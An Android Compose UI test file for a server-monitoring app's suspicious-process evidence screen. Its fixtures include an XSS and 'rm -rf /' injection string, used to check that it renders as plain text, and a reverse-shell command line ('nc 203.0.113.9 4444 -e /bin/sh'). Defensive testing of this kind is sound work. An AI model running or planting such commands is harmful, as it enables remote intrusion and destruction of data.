package com.runovahq.app.ui

import androidx.compose.ui.test.assertCountEquals
import androidx.compose.ui.test.junit4.createComposeRule
import androidx.compose.ui.test.onAllNodesWithText
import androidx.compose.ui.test.onNodeWithContentDescription
import androidx.compose.ui.test.onNodeWithText
import androidx.compose.ui.test.onRoot
import androidx.compose.ui.test.performClick
import androidx.compose.ui.test.performScrollTo
import androidx.test.ext.junit.runners.AndroidJUnit4
import com.github.takahirom.roborazzi.ExperimentalRoborazziApi
import com.github.takahirom.roborazzi.RoborazziOptions
import com.github.takahirom.roborazzi.captureRoboImage
import com.runovahq.app.design.RunovaTheme
import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.annotation.Config
import org.robolectric.annotation.GraphicsMode
import uniffi.runova_ffi.AppView
import uniffi.runova_ffi.ConnectionPhase
import uniffi.runova_ffi.ConnectionView
import uniffi.runova_ffi.DeployScreen
import uniffi.runova_ffi.DeployServerView
import uniffi.runova_ffi.ProblemSeverity
import uniffi.runova_ffi.ProblemView
import uniffi.runova_ffi.ProcessEvidenceItemView
import uniffi.runova_ffi.ProcessEvidenceScreen
import uniffi.runova_ffi.ProcessLineView
import uniffi.runova_ffi.ServerDetailView

@OptIn(ExperimentalRoborazziApi::class)
private val SCREENSHOTS = RoborazziOptions(
    compareOptions = RoborazziOptions.CompareOptions(changeThreshold = 0.01f),
)

private const val HOSTILE = "sh -c '<img src=x onerror=alert(1)> \$(rm -rf /) \"q\"\\nnext'"

private val connected = ConnectionView(1, "Sam's desk", ConnectionPhase.CONNECTED, null, true, null)
private val servers = listOf(DeployServerView("srv1", "Prod", "10.0.0.1", "Online", true, null))
private val problems = listOf(
    ProblemView(
        "alert:41",
        ProblemSeverity.CRITICAL,
        "A suspicious process ran in shop-web-1",
        "php-fpm started a shell (sh)",
        "srv1",
    ),
    ProblemView("alert:42", ProblemSeverity.WARNING, "/ is filling up", "81% full"),
)
private val server = ServerDetailView("srv1", "Prod", false, null, emptyList(), emptyList(), problems, null)

private fun line(depth: UInt, name: String, detail: String, command: String, reasons: List<String> = emptyList()) =
    ProcessLineView(depth, name, detail, command, null, reasons, reasons.isNotEmpty(), emptyList())

private fun evidence(empty: Boolean = false) = ProcessEvidenceScreen(
    serverId = "srv1",
    serverName = "Prod",
    loading = false,
    problem = null,
    notice = null,
    summary = if (empty) null else "1 open, checked 1m ago",
    items = if (empty) {
        emptyList()
    } else {
        listOf(
            ProcessEvidenceItemView(
                id = 7,
                title = "sh, PID 10052",
                reasons = listOf("php-fpm started a shell", "php-fpm started nc"),
                whereWhen = "In shop-web-1, 5m ago, seen 3 times",
                running = "Still running",
                lines = listOf(
                    line(0u, "containerd-shim", "PID 10000, root, 0.1% CPU", "containerd-shim -namespace moby"),
                    line(1u, "php-fpm", "PID 10050, root, 0.1% CPU, main process", "'php-fpm: master process'"),
                    line(2u, "php-fpm", "PID 10051, www-data", "'php-fpm: pool www'"),
                    line(3u, "sh", "PID 10052, www-data, 0.1% CPU", HOSTILE, listOf("php-fpm started a shell")),
                    ProcessLineView(
                        4u,
                        "nc",
                        "PID 10053, www-data, 12.3% CPU",
                        "nc 203.0.113.9 4444 -e /bin/sh",
                        "The command line was cut short.",
                        listOf("php-fpm started nc"),
                        true,
                        listOf("172.18.0.3:41000 → 203.0.113.9:4444"),
                    ),
                ),
                treeNote = null,
            ),
        )
    },
    empty = if (empty) "Nothing suspicious waits for a look." else null,
    readOnly = "Kill, Stop and Mark reviewed are on the computer.",
)

private fun view(screen: ProcessEvidenceScreen?) = appView(
    connection = connected,
    deploy = DeployScreen(servers, false, server, null, null, null, screen),
)

@RunWith(AndroidJUnit4::class)
@GraphicsMode(GraphicsMode.Mode.NATIVE)
@Config(sdk = [35], qualifiers = "w390dp-h844dp-xxhdpi")
class ProcessEvidenceTest {
    @get:Rule val compose = createComposeRule()

    private fun show(view: AppView, processes: ProcessEvidenceIntents = ProcessEvidenceIntents()) {
        compose.setContent {
            RunovaTheme(dark = true) {
                AppRoot(view, "deploy", {}, AppIntents(deploy = DeployIntents(processes = processes)))
            }
        }
    }

    @Test
    fun aSuspiciousProcessProblemOpensItsServersEvidence() {
        val opened = mutableListOf<String>()
        show(view(null), ProcessEvidenceIntents(open = { opened += it }))

        compose.onNodeWithText("A suspicious process ran in shop-web-1").performClick()
        compose.onNodeWithText("/ is filling up").performClick()

        assertEquals(listOf("srv1"), opened)
    }

    @Test
    fun theScreenShowsTheEvidenceAndItsTree() {
        show(view(evidence()))

        compose.onNodeWithText("Suspicious processes").assertExists()
        compose.onNodeWithText("sh, PID 10052").assertExists()
        compose.onNodeWithText("In shop-web-1, 5m ago, seen 3 times").assertExists()
        compose.onNodeWithText("Still running").assertExists()
        // Once as a reason of the evidence and once on the process in the tree.
        compose.onAllNodesWithText("php-fpm started nc").assertCountEquals(2)
        compose.onNodeWithText("PID 10050, root, 0.1% CPU, main process").performScrollTo().assertExists()
        compose.onNodeWithText("172.18.0.3:41000 → 203.0.113.9:4444").performScrollTo().assertExists()
        compose.onNodeWithText("The command line was cut short.").performScrollTo().assertExists()
        compose.onNodeWithText("Kill, Stop and Mark reviewed are on the computer.").performScrollTo().assertExists()
    }

    @Test
    fun aHostileCommandLineShowsAsPlainText() {
        show(view(evidence()))

        compose.onNodeWithText(HOSTILE).performScrollTo().assertExists()
    }

    @Test
    fun nothingOpenSaysSo() {
        show(view(evidence(empty = true)))

        compose.onNodeWithText("Nothing suspicious waits for a look.").assertExists()
    }

    @Test
    fun theScreenLooksRight() {
        show(view(evidence()))

        compose.onRoot().captureRoboImage("src/test/snapshots/deploy-processes.png", SCREENSHOTS)
    }

    @Test
    fun backClosesTheScreen() {
        var closed = false
        show(view(evidence()), ProcessEvidenceIntents(close = { closed = true }))

        compose.onNodeWithContentDescription("Back").performClick()

        assertTrue(closed)
    }
}
